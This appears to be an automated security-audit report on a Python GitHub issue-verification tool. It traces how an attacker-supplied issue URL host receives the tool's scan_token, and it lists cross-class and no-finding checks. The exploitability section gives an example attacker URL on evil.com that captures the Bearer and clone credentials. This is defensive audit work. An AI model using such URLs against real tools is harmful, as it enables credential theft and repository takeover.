# SG-2 LOG Trace Agent Results

**Class group**: LOG (race conditions, cache isolation, credential scope, resource exhaustion, prototype pollution, crypto issues, integer overflow, deserialization)
**Partition**: SG-2 (`--mode=verify`)
**Date**: 2026-07-17

---

## Summary

| Input # | Disposition | Class |
|---------|-------------|-------|
| 2 | CANDIDATE + CROSS-CLASS | LOG (credential scope, CWE-441) + INJ/NAV |
| 9 | CROSS-CLASS | INJ (CWE-88) |
| 10 | CROSS-CLASS | NAV (CWE-22) |
| 20 | CROSS-CLASS | NAV (CWE-22) |
| 21 | CROSS-CLASS | Prompt injection (non-LOG) |
| 22 | CROSS-CLASS | NAV (CWE-22) |
| 24 | CROSS-CLASS | INJ/NAV |
| 25 | CROSS-CLASS | INJ/NAV (CWE-22/88) |

One LOG-class CANDIDATE found: scan_token leaked to attacker-controlled host via the issue URL host with no trusted-host validation.

---

## CANDIDATE

### [VULN-LOG-001] scan_token leaked to attacker-controlled host (no trusted-host validation in verify flow)

- **Input**: #2 — CLI positional `args.targets` (issue URLs), trust=local per inventory but threat model states "Attacker controls: issue URLs (#2)"
- **Class**: CWE-441 (Confused Deputy) / CWE-200 (Information Exposure) — credential scope
- **Severity**: High
- **Location**: `verify.py:194,197,199,307-314`; `_github_verify.py:598,246`; `clone.py:98-103`; `_url.py:114`
- **Gate 0 (intended behavior?)**: NOT design intent. The design supports GitHub Enterprise hosts, but the code derives the API/clone host entirely from the issue URL with zero validation against `config.github.host` or any trusted-host list. Sending the scan_token to an arbitrary host is not a designed feature — it is a missing validation.
- **Gate 1 (reachable?)**: Production-reachable. `run_verify` is the `--mode=verify` entry point (no env gate). `make_client` and `clone_target_repo` are both called unconditionally from `run_verify`.
- **Gate 2a (attacker-controlled?)**: Yes. Per the Phase-1 threat model: "Attacker controls: issue URLs (#2)" and "Attacker profile: any party that can supply issue URLs / issue-body markers to the operator." The `host` is extracted directly from the issue URL (`verify.py:188-194`: `hosts = {ghv.issue_host(u) for u in issue_urls}`; `host = next(iter(hosts))`). The attacker supplies the URL, so the attacker controls the host.
- **Gate 2b (sanitization?)**: No effective sanitization. `parse_issue_url` (`_github_verify.py:123-182`) validates URL format and path shape but NOT the host against `config.github.host`. The homogeneity check (`verify.py:189`) only confirms all URLs share one host, not that the host is trusted. `inject_token` (`_url.py:114`) checks `parsed.hostname.lower() != expected_host.lower()` — but `expected_host` IS the issue URL's host (`github_host=host` at `verify.py:312`), making the check tautological. No `allowed_path_prefixes` is passed to `clone_target_repo` (it does not accept that parameter), so the scan_token attaches to ANY same-host path without restriction. Compare: additional-repo clones (`clone_additional_repo`) DO pass `allowed_token_path_prefixes` and `resolve_repo_hint` checks `allowed_hosts` — but even that allow-list is contaminated by the issue URL host (`verify.py:909`: `allowed_hosts=(host, *config.verify.allowed_clone_hosts)` where `host` is the issue URL host).
- **Gate 3 (new capability?)**: The attacker obtains the `scan_token`, which has GitHub API access (clone target repos + post issues per `config.py:108`). This is a NEW capability — the scan_token is in the "Attacker does NOT control" list. The attacker can now clone private repos the token can access, post issues as the bot identity, and potentially pivot further. No existing path gives the attacker this token.
- **Entry Point**: `--mode=verify` (`python -m agent ... <issue-urls>`)
- **Data Flow**:
  1. `__main__.py:109` — `args.targets` (issue URLs) from CLI positional args
  2. `verify.py:166` — `refs = [ghv.parse_issue_url(url) for url in issue_urls]` (parses owner/repo/number, no host validation)
  3. `verify.py:188-194` — `hosts = {ghv.issue_host(u) for u in issue_urls}`; `host = next(iter(hosts))` (attacker-controlled host extracted)
  4. `verify.py:197` — `make_client(scan_token, verify_ssl=verify_ssl)` → `_github_verify.py:598-599` — `httpx.AsyncClient(headers=_headers(token))` where `_headers` = `{"Authorization": f"Bearer {token}", ...}` (`_github_verify.py:116-120`)
  5. `verify.py:199` — `_fetch_all_issues(client, host, refs, ...)` → `_github_verify.py:246` — `url = f"{api_base(host)}/repos/{ref.owner}/{ref.repo}/issues/{ref.number}"` where `api_base(host)` = `https://{host}/api/v3` for non-github.com hosts (`_github.py:32`). The `Authorization: Bearer <scan_token>` header is sent to the attacker-controlled host.
  6. `verify.py:306-314` — `clone_target_repo(target_repo_url, ..., github_token=scan_token, github_host=host, ...)` → `clone.py:98-103` — `inject_token(repo_url, github_token, github_host, ...)` → `_url.py:114` — tautological host match → token injected as `https://x-access-token:<token>@<attacker-host>/owner/repo.git`. The git clone sends the token in basic auth to the attacker's server.
- **Root Cause**: The verify flow derives the API and clone host entirely from the attacker-controlled issue URL instead of validating it against `config.github.host` (the configured trusted GitHub host). The `inject_token` host check is tautological because `expected_host` is the same issue-URL-derived host. Unlike additional-repo clones, the target-repo clone has no `allowed_token_path_prefixes` restriction.
- **Exploitability**: An attacker supplies an issue URL like `https://evil.com/any/anything/issues/1` to the operator. When the operator runs `--mode=verify`, the scan_token is sent in the `Authorization: Bearer` header to `https://evil.com/api/v3/...` (intercepted by the attacker's server) and as basic auth in the git clone URL. The attacker captures the token and can now access any repo the token can access. Requires social engineering of the operator to pass the malicious URL, but the threat model explicitly lists this as the attacker profile.

---

## CROSS-CLASS (input reaches sink for a DIFFERENT class group)

### CROSS-CLASS (#2, `clone.py:119,250,276`, INJ)
Issue URL (#2) flows to `target_repo_url = f"https://{host}/{owner}/{repo}.git"` (`verify.py:306,647`) → `clone_target_repo` → `shallow_clone`/`clone_at_commit` subprocess argv. The owner/repo from the issue URL reach the git clone URL. `_reject_option_like` (`clone.py:109`) blocks leading-dash, and `--` separator is used, but the URL content itself is attacker-influenced. Suspected class: INJ (CWE-88 argv injection / CWE-918 SSRF).

### CROSS-CLASS (#9, `clone.py:250,276`, INJ)
`args.commit` (#9) flows to `clone_at_commit` → `git fetch ... -- <effective_url> <commit>` and `git checkout --detach <commit>`. `_COMMIT_SHA_RE` (`clone.py:28`) validates 7-40 hex chars before it reaches the argv. Suspected class: INJ (CWE-88) — gated by hex regex, likely SAFE for INJ agent but flag for that agent to confirm.

### CROSS-CLASS (#10, `verify.py:298-301`, NAV)
`args.scratch_dir` (#10) flows to `scratch_root = (...).expanduser().resolve()` → `run_dir.mkdir(parents=True, exist_ok=True)`. Path-traversal sink. `_contained_run_dir` (`verify.py:751-764`) asserts `run_dir.is_relative_to(root)`, but `scratch_base_dir` itself is operator-supplied. Suspected class: NAV (CWE-22).

### CROSS-CLASS (#20, `verify_resolve.py:249,252`, NAV)
`results_dir` (#20, from issue body) flows to `stage_report` → `target = destination_dir / results_dir_name` → `shutil.copytree(downloaded.path, target)`. The `_RE_RESULTS_DIR` regex (`verify_extract.py:88-92`) constrains the character class and rejects `..`. Suspected class: NAV (CWE-22) — the NAV agent should verify the regex blocks all traversal.

### CROSS-CLASS (#21, `verify_runner.py:296`, Prompt injection)
Comment bodies (#21) flow to `comments.md` (`verify_extract.py:329-340`) → `build_kickoff_prompt` (`verify_runner.py:118-153`) → `client.query(prompt)` (`verify_runner.py:296`). The prompt includes attacker-authored comment content. Also flows to `_build_preflight_text` → `extract_cross_repo_references` (LLM call). Suspected class: prompt injection (not INJ/NAV/LOG — LLM-specific).

### CROSS-CLASS (#22, `verify_resolve.py:249,252`, NAV)
`results_dir_name` (#22, second-order from published report dir name) flows to `stage_report` → `shutil.copytree(downloaded.path, target)` where `target = destination_dir / results_dir_name`. Same sink as #20. Suspected class: NAV (CWE-22).

### CROSS-CLASS (#24, `_github_verify.py:246`, INJ/NAV)
GitHub issue number (#24) flows to `f"{api_base(host)}/repos/{ref.owner}/{ref.repo}/issues/{ref.number}"` and `post_disposition` URL construction. `parse_issue_url` validates `n > 0` and `int(number)`. Suspected class: INJ/NAV (URL path injection).

### CROSS-CLASS (#25, `issues_remote_report.py:128,233`, INJ/NAV)
`owner`/`name` from URL (#25) flow to `sparse_path = f"{source_owner}/{source_name}"` → `git sparse-checkout set --no-cone f"/{sparse_path}/*"` (subprocess argv). Also flows to clone URL construction. Suspected class: INJ/NAV (CWE-22 path / CWE-88 argv). Note: #25's owner/name also contribute to the credential-scope finding (VULN-LOG-001) because `clone_target_repo` attaches the scan_token without path-prefix restriction — but the credential leakage is via the HOST (from #2), not the path.

---

## SAFE (LOG-class sinks only)

### SAFE (#20, vulnfix_key — no LOG sink)
`vulnfix_key` is extracted as 16 hex chars (`verify_extract.py:77-78`) and stored in `ExtractedMarkers`. In the verify flow, it is not consumed by any LOG-class sink (no crypto, deserialization, race, cache, or resource-exhaustion operation uses it). It flows to `issues_dedup.py` (not in scope) for matching. NO-MATCH for LOG.

### SAFE (#9 — no LOG sink)
`args.commit` reaches only subprocess argv (INJ) and the `_COMMIT_SHA_RE` regex. No LOG-class sink (no crypto, race, resource exhaustion, integer overflow). NO-MATCH for LOG.

### SAFE (#10 — no LOG sink)
`args.scratch_dir` reaches only `mkdir` / `Path.resolve()` (NAV). No LOG-class sink. NO-MATCH for LOG.

### SAFE (#24 — no LOG sink)
Issue number reaches `int(number)` (Python arbitrary-precision, no integer overflow) and URL path construction (INJ/NAV). No LOG-class sink. NO-MATCH for LOG.

---

## LOG-class sink analysis (no findings)

### Race conditions — NO FINDING
The verify flow is explicitly sequential. `_fetch_all_issues` (`verify.py:498-503`) iterates issues sequentially ("Sequential rather than concurrent"). `_process_clone_request` iterates sources sequentially. `_RunState` (`verify.py:116-127`) is mutated only from one coroutine. `OAuthTokenManager.get_valid_token()` (`auth.py:70-78`) has a check-then-act (expiry check → refresh), but token refresh is idempotent and the verify flow is single-shot async. No concurrent access to shared security-critical state.

### Cache isolation — NO FINDING
No caching of authorization decisions, credentials, or session state with multi-tenant or multi-user keys. `BrokerTokenAuth` (`token_client.py:67-93`) re-resolves the token per request (no in-agent cache). `OAuthTokenManager` caches the access token in process memory until expiry, but this is single-process, single-tenant — no cache-key collision or cross-context leakage.

### Resource exhaustion (CWE-400) — NO FINDING
- **ReDoS**: The regexes in `verify_extract.py` (`_RE_VULNFIX_KEY`, `_RE_FINDING_ID`, `_RE_RESULTS_DIR`) are applied to attacker-controlled issue body (#20). All are linear (character classes with `+`, no nested quantifiers, no alternation with overlap). No catastrophic backtracking. The regexes in `_url.py` (`_BASIC_AUTH_RE`, `_BEARER_RE`, `_QUERY_TOKEN_RE`, `_RAW_TOKEN_RE`) are also linear and applied to URLs/log text, not large attacker input.
- **Unbounded allocation**: Comment/event/edits fetch is bounded by `max_comment_pages` (20), `max_timeline_bytes` (5MB), `max_event_pages` (20), `max_edit_diff_bytes` (200KB), `max_edit_total_bytes` (5MB) (`_github_verify.py:38-42`, `config.py:266-270`). `_build_preflight_text` concatenates comments but is bounded by the per-issue `max_timeline_bytes`. The number of issue URLs (`nargs="+"`) is technically unbounded but is local/operator-controlled — DESIGN-INTENT.
- **Request DTO collections**: N/A — CLI tool, not REST API with request bodies.
- **Recursive parsing**: `json.loads` at `verify_runner.py:196,206` parses the disposition JSON (written by the LLM skill, not directly attacker-controlled). Python's `json.loads` does not have the billion-laughs problem (that is XML-specific). No pickle/yaml.load/unserialize anywhere in scope.

### Prototype pollution — N/A
Python codebase. Prototype pollution is JS-only (CWE-1321). No applicable sinks.

### Crypto issues — NO FINDING
- **Hardcoded secrets**: No hardcoded secrets in source. Tokens come from config/env (`config.py:582-583`).
- **Weak algorithms**: `hashlib.sha256` (`verify.py:1061`) used only for collision-free subdir naming, not security. No MD5/SHA1/DES/RC4.
- **Insecure RNG**: No `random` module used for security purposes.
- **Disabled TLS validation**: `resolve_verify(config.tls)` (`auth.py:37-42`) returns `True` (system trust) or a cert path — never `False`. `make_client` (`_github_verify.py:591-599`) passes `verify=verify_ssl`. `OAuthTokenManager._refresh` (`auth.py:82`) uses `httpx.Client(verify=self._verify)`. `build_settings.py:88` sets `NODE_TLS_REJECT_UNAUTHORIZED=""` which BLANKS any inherited `=0` value (defensive — empty string is not `'0'`, so Node.js TLS validation stays enabled). No `verify=False`, no `rejectUnauthorized: false`, no `--insecure`.

### Integer overflow — NO FINDING
Python integers are arbitrary precision. `int(number)` in `parse_issue_url` cannot overflow. No allocation sizes, array indices, or loop bounds computed from user-controlled values.

### Deserialization — NO FINDING
`json.loads` (`verify_runner.py:196,206`, `token_client.py:106`) is Python's standard JSON parser — it reconstructs dicts/lists, not arbitrary objects, and does not execute code. No `pickle`, `yaml.load`, `ObjectInputStream`, or `unserialize` anywhere in scope.

### Sensitive data in logs (CWE-532) — NO FINDING
`clone.py` and `issues_remote_report.py` use `redact()` (`_url.py:28-48`) on all URL/stderr before logging. `verify_runner.py:292` logs the prompt (paths + fixed_ids, no secrets). `verify.py:534-553` logs edit diffs and body snippets (user-controlled content, explicitly DESIGN-INTENT per the inline comment — diagnostic logging for forensics). The `redact()` function has a documented residual risk for novel token formats (VULN-012), but this is already tracked as accepted risk.

---

## Absent-input analysis — NO FINDING

- `args.targets` (#2): `nargs="+"` — argparse rejects empty. `if not issue_urls: return _EXIT_BAD_ARGS` (`verify.py:157-163`) fails closed.
- `args.commit` (#9): Optional — absent means clone HEAD. No security gate bypassed.
- `args.scratch_dir` (#10): Optional — absent falls back to `config.verify.scratch_base_dir`. No security gate bypassed.
- `scan_token` check (`verify.py:174-180`): `if not scan_token: return _EXIT_AUTH_FAILURE` — fails closed (deny).
- No conditional validation bypass (CVB) patterns found where omitting an input skips a security check.

## Authentication branch enumeration — NO FINDING

The verify flow has a single auth path: `scan_token = get_github_token("scan", config)` (`verify.py:174`). No multi-auth branching, no weaker-credential branch, no unverified-identity path. The token is checked once and fails closed if absent.
